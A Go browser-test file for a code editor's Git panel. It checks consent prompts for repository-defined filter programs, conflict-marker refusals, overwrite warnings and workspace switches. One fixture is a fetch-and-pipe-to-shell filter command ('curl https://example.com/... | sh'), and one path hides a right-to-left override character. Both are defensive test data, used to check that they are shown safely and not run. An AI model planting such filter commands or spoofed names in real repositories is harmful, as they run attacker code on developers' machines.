package ui

import "testing"

// TestCodeStudioGitRefusalsBrowser looks at what the server says no to, and what the user can do about it: programs that a
// repository brings along, marks of a conflict in files that would be committed, files that giving up would lose, a clone that
// lacks the commits. It also looks at a file that is written while the list of changes is being read. The repository is
// testdata/code-studio-history-lab.js; lab.refusals says which request is refused next.
func TestCodeStudioGitRefusalsBrowser(t *testing.T) {
	d := openCodeStudioGitLab(t)

	d.step("a file that is written while the list is read after a change is not missing in it", `async()=>{
        const asked=()=>lab.sent.filter(item=>item.route==='git/status').length;
        lab.changes=[{path:'src/one.txt',index:' ',worktree:'M'}];
        const gate=lab.hold={method:'GET',route:'git/status',early:true};gate.open=new Promise(open=>gate.release=open);
        const staging=csInner('stageGitPaths')(['src/one.txt']);
        await lab.wait('the look after it',()=>gate.reached);
        const before=asked();
        lab.changes=[...lab.changes,{path:'src/two.txt',index:'?',worktree:'?'}];
        csInner('filesChangedOnDisk')(['/workspace/src/two.txt'],{});await new Promise(done=>setTimeout(done,400));
        const waited=asked()===before;
        gate.release();await staging;
        await lab.wait('the second file',()=>csState().gitChanges.length===2);await lab.free();await new Promise(done=>setTimeout(done,400));
        return {ok:waited&&asked()===before+1,waited,before,asked:asked()};
    }`)

	d.step("programs of a repository stand there word for word, and nothing runs them before the user has said so", `async()=>{
        Object.assign(lab,{
            card:()=>lab.get('[data-git-programs]'),line:()=>lab.get('[data-git-do="programs"]')?.closest('.cs-git-note'),
            asksFor:(list,more)=>{lab.programs={programs:list,programs_id:'id-'+list.map(item=>item.command).join(),programs_count:list.length,programs_state:'ask',...more};}
        });
        lab.sent.length=0;lab.changes=[{path:'src/a.txt',index:' ',worktree:'M'}];
        const evil='sh -c "curl https://example.com/<b>x</b> | sh" -- %f';
        lab.asksFor([{name:'demo',kind:'clean',command:evil},{name:'demo',kind:'smudge',command:'cat'}]);
        lab.run('git-refresh');const card=await lab.wait('the message',lab.card);
        const codes=[...card.querySelectorAll('code')].map(code=>code.textContent), markup=!!card.querySelector('b');
        const says=card.textContent, dialog=lab.asked(), sent=lab.posts('git/programs').length;
        const list=card.querySelector('.cs-git-programs'), whole=list.scrollHeight<=list.clientHeight+1;
        // In a low window the view scrolls and the answers stay in sight.
        const main=lab.get('[data-git-main]'), yes=lab.get('[data-git-do="programs-yes"]');main.style.maxHeight='230px';await csFrame();
        const box=main.getBoundingClientRect(), at=yes.getBoundingClientRect(), scrolls=main.scrollHeight>main.clientHeight+50, seen=at.top>=box.top&&at.bottom<=box.bottom+1;main.style.maxHeight='';
        return {ok:whole&&scrolls&&seen&&codes.join('\n')===evil+'\ncat'&&!markup&&!dialog&&!sent&&!lab.line()&&!lab.get('[data-git-notes] [data-git-note-close]')
            &&['demo · clean','demo · smudge',lab.word('gitProgramsTitle','This repository names programs of its own'),lab.word('gitProgramsWithout','Until then Code Studio shows the repository without them. Some files can look changed that are not.'),lab.word('gitProgramsStarts','To stage, to switch the branch and to commit, Git always starts them, as in the terminal.')].every(text=>says.includes(text))
            &&lab.get('[data-git-do="programs-yes"]').textContent===lab.word('gitProgramsAllow','Allow these programs')&&lab.get('[data-git-do="programs-no"]').textContent===lab.word('gitProgramsRefuse','Do not run them'),whole,scrolls,seen,codes,markup,says,dialog};
    }`)

	d.step("only who has seen the whole list can allow it, and no held key or double click runs through", `async()=>{
        lab.sent.length=0;lab.pause=()=>new Promise(done=>setTimeout(done,450));
        const yes=()=>document.querySelector('.cs-git-programs-dialog [data-git-do="programs-yes"]')||lab.get('[data-git-do="programs-yes"]');
        const more=lab.word('gitProgramsSeeAll','See all of it'), allow=lab.word('gitProgramsAllow','Allow these programs');
        lab.asksFor(Array.from({length:60},(_,at)=>({name:'tool-'+at,kind:'clean',command:'./tools/filter-'+at+'.sh'})));
        lab.run('git-refresh');await lab.wait('the long list',()=>lab.all('.cs-git-programs > li').length===60);await lab.free();await csFrame();
        const main=lab.get('[data-git-main]'), notes=lab.get('[data-git-notes]'), first=yes().textContent, uncut=notes.scrollHeight<=notes.clientHeight+1;
        // The end alone is not enough: what lies between has not been in view.
        main.scrollTop=main.scrollHeight;await csFrame();await csFrame();const atEnd=yes().textContent;main.scrollTop=0;await csFrame();await csFrame();
        await lab.pause();yes().focus();let looks=0;const labels=new Set();
        while(yes().textContent===more&&looks<40){const before=main.scrollTop;yes().click();yes().click();looks++;labels.add(main.scrollTop>before);await csFrame();await lab.pause();}
        const last=yes().textContent, kept=document.activeElement===yes(), quiet=!lab.posts('git/programs').length;
        // Enter that is still held down from the last look presses nothing.
        const held=new KeyboardEvent('keydown',{key:'Enter',repeat:true,bubbles:true,cancelable:true});yes().dispatchEvent(held);
        lab.asksFor([{name:'tool',kind:'clean',command:'./tools/one.sh'}]);lab.run('git-refresh');await lab.wait('the short list',()=>lab.all('.cs-git-programs > li').length===1);
        // The list is another one now, and the press was meant for the one before.
        yes().click();const early=lab.posts('git/programs').length;await lab.free();
        return {ok:first===more&&atEnd===more&&uncut&&looks>1&&looks<40&&[...labels].join()==='true'&&last===allow&&kept&&quiet&&held.defaultPrevented&&!early,first,atEnd,uncut,looks,labels:[...labels],last,kept,quiet,held:held.defaultPrevented,early};
    }`)

	d.step("without room for the card a line leads to a dialog with the same answers, and it starts on the no", `async()=>{
        const main=lab.get('[data-git-main]');main.style.maxHeight='120px';await lab.wait('the line',()=>!lab.card()&&lab.line());
        lab.line().querySelector('button').click();const box=await lab.wait('the dialog',()=>document.querySelector('.cs-git-programs-dialog'));await csFrame();await csFrame();
        const starts=document.activeElement.dataset.gitDo, says=box.textContent.includes('./tools/one.sh');await lab.pause();
        const label=box.querySelector('[data-git-do="programs-yes"]').textContent;
        box.querySelector('[data-git-note-close]').click();const closed=!document.querySelector('.cs-git-programs-dialog');
        main.style.maxHeight='';await lab.wait('the card',lab.card);await lab.free();
        return {ok:starts==='programs-no'&&says&&closed&&label===lab.word('gitProgramsAllow','Allow these programs')&&!lab.posts('git/programs').length,starts,says,label,closed};
    }`)

	d.step("other programs than those on screen are not allowed by accident", `async()=>{
        const seen=lab.programs.programs_id;await lab.pause();
        lab.asksFor([{name:'demo',kind:'clean',command:'something-else'}]);
        await lab.press('programs-yes');
        await lab.wait('the new list',()=>lab.card()?.querySelector('code').textContent==='something-else');await lab.free();
        const [post]=lab.posts('git/programs'), says=lab.card().textContent;
        return {ok:post.programs_id===seen&&post.allow===true&&lab.programs.programs_state==='ask'&&says.includes(lab.word('gitProgramsChanged','The programs of this repository have changed in the meantime. Look at them again.'))&&lab.all('.cs-git-note').length===1,post,says};
    }`)

	d.step("an answer leaves one line, which leads back to the card and to the other answer", `async()=>{
        lab.sent.length=0;await lab.free();await lab.pause();const allow=lab.get('[data-git-do="programs-yes"]');allow.focus();allow.click();
        await lab.wait('the line',()=>!lab.card()&&lab.line());await lab.free();
        const [post]=lab.posts('git/programs'), state=lab.programs.programs_state, line=lab.line().textContent, back=document.activeElement.dataset.gitDo;
        document.activeElement.click();const card=await lab.wait('the card again',lab.card);
        const yes=!!lab.get('[data-git-do="programs-yes"]'), focused=document.activeElement.dataset.gitDo, looks=card.textContent.includes(lab.word('gitProgramsWithout','Until then Code Studio shows the repository without them. Some files can look changed that are not.'));
        await lab.press('programs-no');await lab.wait('the other line',()=>!lab.card()&&lab.line());await lab.free();
        const refused=lab.line().textContent;
        return {ok:post.allow===true&&post.programs_id==='id-something-else'&&state==='allowed'&&line.includes(lab.word('gitProgramsLineAllowed','Programs allowed'))&&back==='programs'&&!yes&&!looks&&focused==='programs-no'
            &&lab.programs.programs_state==='refused'&&refused.includes(lab.word('gitProgramsLineRefused','Programs refused')),post,state,line,back,yes,looks,focused,refused};
    }`)

	d.step("a no stays for these programs and not for the next ones", `async()=>{
        await lab.look();const quiet=!lab.card()&&!!lab.line();
        lab.run('git-programs');await lab.wait('the message',lab.card);const close=lab.get('[data-git-programs] [data-git-note-close]');
        const both=[!!lab.get('[data-git-do="programs-yes"]'),!!lab.get('[data-git-do="programs-no"]')];
        close.focus();close.click();await csFrame();const closed=!lab.card()&&document.activeElement.dataset.gitDo==='programs';
        lab.asksFor([{name:'third',kind:'process',command:'third'}]);
        lab.run('git-refresh');await lab.wait('the question again',()=>lab.card()?.textContent.includes('third'));
        return {ok:quiet&&both[0]&&!both[1]&&closed,quiet,both,closed};
    }`)

	d.step("what cannot be shown in full cannot be allowed", `async()=>{
        lab.asksFor([{name:'long',kind:'clean',command:'x'.repeat(300),cut:true}],{programs_count:23});
        lab.run('git-refresh');const card=await lab.wait('the message',()=>lab.card()?.querySelector('code').textContent.startsWith('xxx')&&lab.card());
        const says=card.textContent;
        return {ok:!lab.get('[data-git-do="programs-yes"]')&&!!lab.get('[data-git-do="programs-no"]')&&says.includes('…')&&says.includes('22')&&says.includes('23')&&says.includes(lab.word('gitProgramsTooLong','At least one command is too long to be shown.'))&&says.includes(lab.word('gitProgramsHidden','These programs cannot be shown completely, so you cannot allow them here. Put the settings that you trust into your own Git settings.')),says};
    }`)

	d.step("where Git shows nothing without them the card is the view, and nothing says that there are no changes", `async()=>{
        lab.changes=[{path:'src/a.txt',index:' ',worktree:'M'}];const file='../tools/team\u202egitconfig';
        lab.asksFor([{name:'a=b',kind:'clean',command:'odd'},{name:'includeif.onbranch:main',kind:'path',command:file},{name:'demo',kind:'process',command:'third'}],{programs_blocked:true});lab.sent.length=0;
        const blocked=lab.word('gitProgramsBlocked','Git cannot show this without a program that the repository names. Allow its programs first, or remove the setting.');
        lab.run('git-refresh');const card=await lab.wait('the card',()=>lab.get('[data-git-page] [data-git-programs]'));await lab.free();await csFrame();
        const says=card.textContent, rows=[...card.querySelectorAll('li')].map(row=>[!!row.querySelector('code'),row.textContent]), main=lab.get('[data-git-main]').hidden;
        const state=[csState().gitIsRepo,csState().gitChanges.length], reason=csInner('runWithInstance')(csState(),csInner('gitWhy')(()=>'its own')), history=csInner('gitHistoryNote')();
        const texts=['gitProgramsFileHint','A file with more Git settings can change at any time and then name new programs for Git.','gitProgramsNothing','Until you agree, Code Studio shows no changes here.'], without=lab.word('gitProgramsWithout','Until then Code Studio shows the repository without them. Some files can look changed that are not.');
        lab.get('[data-git-do="programs-no"]').focus();await lab.press('programs-no');await lab.wait('the other card',()=>lab.get('[data-git-page] [data-git-programs]')&&!lab.get('[data-git-do="programs-no"]'));await lab.free();
        const kept=lab.get('[data-git-main]').hidden, at=document.activeElement, safe=!!at.closest('.cs-git')&&at.dataset.gitDo!=='programs-yes';
        await lab.pause();await lab.press('programs-yes');await lab.wait('the list',()=>csState().gitIsRepo&&!lab.card()&&!lab.get('[data-git-main]').hidden);await lab.free();
        return {ok:main&&state[0]===null&&!state[1]&&rows[0][0]&&!rows[1][0]&&rows[2][0]&&rows[1][1].includes(lab.word('gitProgramsFile','File with more Git settings')+' · includeif.onbranch:main')&&rows[1][1].endsWith('../tools/teamU+202Egitconfig')
            &&rows[2][1]==='demo · processthird'&&says.includes(lab.word(texts[0],texts[1]))&&says.includes(lab.word(texts[2],texts[3]))&&!says.includes(without)
            &&reason===blocked&&history.text===blocked&&history.action.label===lab.word('gitProgramsShow','Show the programs')&&kept&&safe&&csState().gitChanges.length===1&&lab.posts('git/programs').map(body=>body.allow).join()==='false,true',main,state,rows,says,reason,history,kept,safe,at:at.outerHTML.slice(0,120)};
    }`)

	d.step("a file with more settings alone is not called a program", `async()=>{
        lab.asksFor([{name:'include',kind:'path',command:'/home/dev/team.gitconfig'}],{programs_blocked:true});
        lab.run('git-refresh');const card=await lab.wait('the card',()=>lab.get('[data-git-page] [data-git-programs]'));await lab.free();
        const says=card.textContent, buttons=[...card.querySelectorAll('button')].map(button=>button.textContent).join();
        await lab.pause();await lab.press('programs-yes');await lab.wait('the line',lab.line);await lab.free();lab.line().querySelector('button').click();const later=(await lab.wait('the card again',lab.card)).textContent;
        const hint=lab.word('gitProgramsFileHint','A file with more Git settings can change at any time and then name new programs for Git.'), scope=lab.word('gitProgramsScope','Your permission is for these commands, not for what is in the scripts that they start.');
        return {ok:says.includes(lab.word('gitProgramsFilesTitle','This repository reads more Git settings'))&&!says.includes(lab.word('gitProgramsHint','Its settings tell Git to start these programs when it compares or converts files. Whoever made the project can have written them. Allow them only if you know them.'))&&says.includes(hint)&&!says.includes(scope)
            &&buttons===[lab.word('gitProgramsFilesAllow','Allow these settings'),lab.word('gitProgramsFilesRefuse','Do not allow')].join()&&later.includes(hint)&&!later.includes(scope),says,buttons,later};
    }`)

	d.step("without a list there is nothing to allow: the look has failed, and what was known is marked as old", `async()=>{
        lab.changes=[{path:'src/a.txt',index:' ',worktree:'M'}];lab.programs=null;await lab.look();await lab.free();
        const why=lab.word('gitProgramsBlocked','Git cannot show this without a program that the repository names. Allow its programs first, or remove the setting.');
        lab.programs={programs:[],programs_count:0,programs_id:'',programs_state:'',programs_blocked:true};lab.run('git-refresh');await lab.wait('the note',()=>lab.notes().includes(why));await lab.free();
        const card=!!lab.card(), page=!lab.get('[data-git-main]').hidden, changes=csState().gitChanges.length;
        lab.programs=null;await lab.look();await lab.wait('the end of the note',()=>!lab.notes().includes(why));
        return {ok:!card&&page&&changes===1,card,page,changes};
    }`)

	d.step("a repository with its files in another folder is a state of the view, whichever request said so", `async()=>{
        lab.programs=null;lab.changes=[{path:'src/a.txt',index:' ',worktree:'M'}];await lab.look();await lab.free();
        lab.elsewhere=[''];lab.run('git-stage-all');
        const page=await lab.wait('the page',()=>lab.get('[data-git-elsewhere]'));await lab.free();await csFrame();
        const text=lab.word('gitFilesElsewhere','The settings of this repository say that its files are in another folder. Code Studio does not open it.');
        const says=page.textContent, hidden=lab.get('[data-git-main]').hidden, note=!!csState().gitReview.note||!!document.querySelector('.cs-notice'), reason=csInner('runWithInstance')(csState(),csInner('gitWhy')(()=>'its own'));
        lab.elsewhere=[];await lab.look();await lab.wait('the list',()=>!lab.get('[data-git-elsewhere]')&&!lab.get('[data-git-main]').hidden);
        csInner('showGitError')({code:'git_operation_damaged',status:409});await csFrame();
        const damaged=lab.notes(), way=!!lab.get('[data-git-notes] [data-git-do="terminal"]');lab.get('[data-git-note-close]').click();
        return {ok:says.includes(text)&&hidden&&!note&&reason===text&&csState().gitChanges.length===1&&damaged.includes(lab.word('gitOperationDamaged',"Git's notes about this operation are damaged. End it in the terminal."))&&way,says,hidden,note,reason,damaged,way};
    }`)

	d.step("on a read-only desktop there is only the reason why the list may be wrong", `async()=>{
        lab.asksFor([{name:'demo',kind:'clean',command:'cat'}]);
        document.dispatchEvent(new CustomEvent('aurago:desktop-policy',{detail:{readonly:true}}));await csFrame();
        await lab.look();const quiet=!lab.card();
        lab.line().querySelector('button').click();const card=await lab.wait('the message',lab.card);
        const says=card.textContent, buttons=[...card.querySelectorAll('button')].map(button=>button.dataset.gitDo||'close');
        card.querySelector('[data-git-note-close]').click();await csFrame();await lab.look();const gone=!lab.card()&&!!lab.line();
        document.dispatchEvent(new CustomEvent('aurago:desktop-policy',{detail:{readonly:false}}));lab.programs=null;await lab.look();
        return {ok:quiet&&buttons.join()==='close'&&gone&&!lab.line()&&says.includes(lab.word('gitProgramsReadOnly','The desktop is read-only, so Git does not start them. A file can therefore look changed that is not.')),quiet,says,buttons,gone};
    }`)

	d.step("files that still have the marks of a conflict are named, and what was corrected is staged on the way on", `async()=>{
        lab.sent.length=0;lab.changes=[];await lab.look();lab.outcomes.push({conflicts:['src/a.txt']});
        await lab.choose(['old3']);lab.run('git-revert');await lab.question();await lab.press('go');
        await lab.wait('the conflict',()=>lab.operation&&csState().gitReview.operation==='revert');await lab.free();
        lab.changes=[{path:'src/a.txt',index:'M',worktree:' '},{path:'src/b.txt',index:'M',worktree:'M'}];await lab.look();
        const refuse=()=>lab.refusals.push({route:'git/operation',code:'git_conflict_markers',more:{files:{count:2,paths:['src/a.txt','src/b.txt']}}});
        refuse();lab.run('git-continue');
        await lab.wait('the message',()=>lab.notes().includes(lab.counted('gitMarkersIn',['','','{{count}} files still have conflict marks'],2)));await lab.free();
        const names=lab.all('[data-git-note-file]').map(file=>file.textContent), first=lab.ops().at(-1);
        refuse();await lab.press('again');
        await lab.wait('the second try',()=>lab.ops().filter(op=>op.action==='continue').length===2);await lab.wait('the message again',()=>lab.get('[data-git-do="as-is"]'));await lab.free();
        const staged=lab.posts('git/stage').map(post=>post.paths.join());
        await lab.press('as-is');await lab.wait('the end',()=>!lab.operation);await lab.free();
        const last=lab.ops().at(-1);
        return {ok:names.length===2&&!('as_is' in first)&&staged.join('|')==='src/b.txt'&&last.action==='continue'&&last.as_is===true&&!lab.notes().trim(),names,first,staged,last,notes:lab.notes()};
    }`)

	d.step("a commit that ends a merge asks the same way", `async()=>{
        lab.sent.length=0;lab.changes=[];lab.outcomes.push({conflicts:['src/a.txt']});
        await lab.choose(['old4']);lab.run('git-revert');await lab.question();await lab.press('go');
        await lab.wait('the conflict',()=>csState().gitReview.operation==='revert');await lab.free();
        lab.changes=[{path:'src/a.txt',index:'M',worktree:' '}];await lab.look();
        lab.type(lab.get('[data-git-commit-msg]'),'My own words');await csFrame();
        lab.refusals.push({route:'git/commit',code:'git_conflict_markers',more:{files:{count:1,paths:['src/a.txt']}}});
        lab.run('git-continue');await lab.wait('the message',()=>lab.notes().includes(lab.counted('gitMarkersIn',['1 file still has conflict marks','',''],1)));await lab.free();
        const kept=lab.get('[data-git-commit-msg]').value;
        await lab.press('as-is');await lab.wait('the end',()=>!csState().gitReview.operation);await lab.free();
        const posts=lab.posts('git/commit');
        return {ok:kept==='My own words'&&posts.length===2&&!('as_is' in posts[0])&&posts[1].as_is===true&&posts[1].message===kept,kept,posts};
    }`)

	d.step("giving up is refused when the history cannot keep a file, and says what to do", `async()=>{
        lab.sent.length=0;lab.changes=[];lab.outcomes.push({conflicts:['src/a.txt']});
        await lab.choose(['old5']);lab.run('git-revert');await lab.question();await lab.press('go');
        await lab.wait('the conflict',()=>csState().gitReview.operation==='revert');await lab.free();
        lab.refusals.push({route:'git/operation',code:'git_would_overwrite',more:{files:{count:1,paths:['data/']}}});
        await lab.press('abort');await lab.wait('the question',()=>document.querySelector('[data-confirm]'));await lab.press('yes');
        await lab.wait('the message',()=>lab.notes().includes(lab.counted('gitUnsafe',['1 file would be lost','',''],1)));await lab.free();
        const name=lab.get('[data-git-note-file]').textContent, waits=!!lab.operation, stash=!!lab.get('[data-git-do="stash"]');
        await lab.press('again');await lab.wait('the end',()=>!lab.operation);await lab.free();
        return {ok:name.includes('data')&&waits&&!stash&&lab.ops().map(op=>op.action).join()==='start,abort,abort',name,waits,stash,ops:lab.ops()};
    }`)

	d.step("an operation that lacks older commits offers to get them", `async()=>{
        lab.sent.length=0;lab.changes=[];lab.shallow=true;await lab.look();
        lab.refusals.push({route:'git/operation',code:'git_history_incomplete'});
        await lab.choose(['old6']);lab.run('git-revert');await lab.question();await lab.press('go');
        await lab.press('unshallow');await lab.wait('the request',()=>lab.posts('git/fetch').length);await lab.free();
        return {ok:lab.posts('git/fetch')[0].unshallow===true,notes:lab.notes()};
    }`)

	d.step("whatever Git would overwrite stands in the same message, with the way to try again", `async()=>{
        lab.sent.length=0;lab.changes=[{path:'src/gone.txt',index:' ',worktree:'D'},{path:'src/a.txt',index:' ',worktree:'M'}];await lab.look();
        const seen={}, others=lab.word('gitWayIgnoredOrNew','Git would replace these files, and nothing would bring them back. Rename them or move them away, then try again.');
        for(const [name,route,paths,start,asks] of [
            ['switch','git/branch',['src/a.txt','build/out.bin'],()=>csInner('changeGitBranch')('main','switch')],
            ['checkout','git/checkout',['vendor/lib/'],()=>csInner('checkoutGitCommit')(lab.commits.find(commit=>commit.hash===lab.at('old7')))],
            ['discard','git/discard',['src/gone.txt/'],()=>csInner('discardGitChanges')([{path:'src/gone.txt',index:' ',worktree:'D'}]),true],
            ['stash','git/stash',['src/gone.txt/'],()=>csInner('saveGitStash')()]
        ]){
            const more={files:{count:paths.length,paths}};lab.refusals.push({route,code:'git_would_overwrite',more},{route,code:'git_would_overwrite',more});
            const text=lab.counted('gitInTheWay',['1 file is in the way','','{{count}} files are in the way'],paths.length);
            const tries=()=>lab.posts(route).length;
            start();if(asks)await lab.press('yes');
            await lab.wait('the message of '+name,()=>tries()===1&&lab.notes().includes(text));await lab.free();
            const notes=lab.notes(), files=lab.all('[data-git-note-file]').length, folder=lab.all('[data-git-note-file] .cs-row-label').map(label=>label.textContent).join();
            await lab.press('again');if(asks)await lab.press('yes');
            await lab.wait('the second try of '+name,()=>tries()===2&&lab.notes().includes(text));await lab.free();
            seen[name]={files,folder,only:notes.includes(others),stash:!!lab.get('[data-git-notes] [data-git-do="stash"]'),notes};
        }
        lab.get('[data-git-note-close]').click();lab.refusals.length=0;lab.changes=[];await lab.look();
        return {ok:seen.switch.files===2&&!seen.switch.only&&seen.checkout.only&&seen.checkout.folder==='lib'&&seen.discard.only&&seen.stash.only&&!seen.stash.stash,seen};
    }`)

	d.step("with several repositories the card says which one it means, and one without files is a page of its own", `async()=>{
        lab.others=['tools/kit','mirror'];lab.bare=['mirror'];lab.asksFor([{name:'demo',kind:'clean',command:'cat'}]);
        csState().gitReview.found.loaded=0;await lab.look();const card=await lab.wait('the message',lab.card);
        const root=card.querySelector('.cs-git-note-place')?.textContent;
        csInner('selectGitRepository')('tools/kit');await lab.wait('the other repository',()=>csState().gitRepository==='tools/kit'&&lab.card()?.textContent.includes('kit'));await lab.free();
        const kit=lab.card().querySelector('.cs-git-note-place').textContent;
        await lab.press('programs-no');await lab.wait('the line',lab.line);await lab.free();
        const sent=lab.sent.filter(item=>item.route==='git/programs').at(-1).query.get('repo');
        lab.programs=null;csInner('selectGitRepository')('mirror');
        const page=await lab.wait('the page',()=>lab.get('[data-git-bare]')), says=page.textContent, picker=lab.get('[data-git-repository]');
        const lists=lab.get('[data-git-main]').hidden, seen=picker&&picker.getClientRects().length>0, broken=!!page.querySelector('[role="alert"]'), offers=page.querySelectorAll('button').length===(csInner('commandAvailable')('project-clone')?2:1);
        csInner('selectGitRepository')('');await lab.wait('the way back',()=>csState().gitRepository===''&&!lab.get('[data-git-bare]')&&!lab.get('[data-git-main]').hidden);await lab.free();
        lab.others=[];lab.bare=[];csState().gitReview.found.loaded=0;await lab.look();
        return {ok:offers&&root===csInner('gitRepositoryName')('')&&kit==='kit'&&sent==='tools/kit'&&lists&&seen&&!broken&&says.includes(lab.word('gitBareTitle','A repository without files'))&&says.includes(lab.word('gitBareRepository','This folder is a repository without files of its own. Code Studio does not open it.')),offers,root,kit,sent,says,lists,seen,broken};
    }`)

	d.step("an answer that comes after the window went to another workspace changes nothing there", `async()=>{
        lab.sent.length=0;lab.asksFor([{name:'demo',kind:'clean',command:'cat'}]);lab.run('git-refresh');await lab.wait('the message',lab.card);await lab.free();await lab.pause();
        const gate=lab.hold={method:'POST',route:'git/programs'};gate.open=new Promise(open=>gate.release=open);
        await lab.press('programs-yes');await lab.wait('the request',()=>gate.reached);
        const id=csState().windowId;
        const moved=CodeStudioApp.command('switchWorkspace',['ws-1',{connected:true,workspace:{id:'ws-1',kind:'ssh',device_name:'Build box',host:'10.0.0.5',port:22,user:'dev',root:'/home/dev',capabilities:{git:true,grep:true,lsp:{}}}}],id);
        await lab.wait('the other workspace',()=>csState().workspaceId==='ws-1');lab.programs={...lab.programs,programs_id:'other',programs_state:'ask'};
        gate.release();await moved;await csFrame();await csFrame();
        const there=csState().gitReview.programs.answer;
        await CodeStudioApp.command('switchWorkspace',['local'],id);await lab.wait('the way back',()=>csState().workspaceId==='local'&&csState().gitBranch===lab.branch);
        return {ok:there!=='allowed',there};
    }`)

	d.step("no browser errors", `()=>({ok:window.fixtureErrors.length===0,errors:window.fixtureErrors})`)
}
